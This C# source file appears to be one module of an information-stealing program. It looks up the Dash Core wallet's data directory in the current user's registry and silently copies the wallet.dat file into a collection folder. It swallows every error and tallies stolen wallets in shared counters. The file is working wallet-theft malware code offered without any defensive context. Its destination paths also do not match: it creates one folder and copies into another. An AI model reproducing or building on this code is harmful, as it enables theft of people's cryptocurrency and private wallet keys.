using Microsoft.Win32;
using System.IO;

namespace SHARP
{
    class DashCore
    {
        public static void DSHcoinStr(string directorypath) 
        {
            try
            {
                RegistryKey registryKey = Registry.CurrentUser.OpenSubKey("Software").OpenSubKey("Dash").OpenSubKey("Dash-Qt");
                Directory.CreateDirectory(directorypath + "\\Wallets\\DashCore\\");
                File.Copy(registryKey.GetValue("strDataDir").ToString() + "\\wallet.dat", directorypath + "\\DashCore\\wallet.dat");
                Counting.dashcore++;
                Counting.Wallets++;
            }
            catch { return; }
        }
    }
}
